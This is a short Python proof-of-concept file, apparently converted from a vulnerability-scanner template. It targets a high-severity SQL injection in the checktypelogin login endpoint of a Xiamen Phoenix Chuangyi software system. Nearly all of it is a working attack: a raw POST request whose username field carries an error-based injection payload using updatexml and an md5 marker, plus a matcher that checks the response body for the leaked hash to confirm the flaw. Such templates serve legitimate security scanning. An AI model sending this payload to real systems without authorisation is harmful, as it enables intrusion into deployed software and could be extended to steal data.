# -*- coding: utf-8 -*-
# POC: 厦门凤凰创壹软件有限公司系统checktypelogin文件SQL注入  [severity: high]
# 源文件: 100vr-sqli.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': '100vr-sqli',
 'info': {'name': '厦门凤凰创壹软件有限公司系统checktypelogin文件SQL注入',
          'author': 'Str1am',
          'severity': 'high',
          'tags': '100vr,sqli'},
 'requests': [{'raw': ['POST /100vr/login/checktypelogin/ HTTP/1.1\n'
                       'Host: {{Hostname}}\n'
                       'Content-Type: application/x-www-form-urlencoded; charset=UTF-8\n'
                       '\n'
                       "username=TestJu' or "
                       'updatexml(1,concat(0x7e,md5(45643)),1))%23&password=TestJun&remember=TestJun\n'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'word',
                             'words': ['0b32d6a87c09c32b3cd90dfd5ef5699'],
                             'part': 'body',
                             'condition': 'and'}]}]}
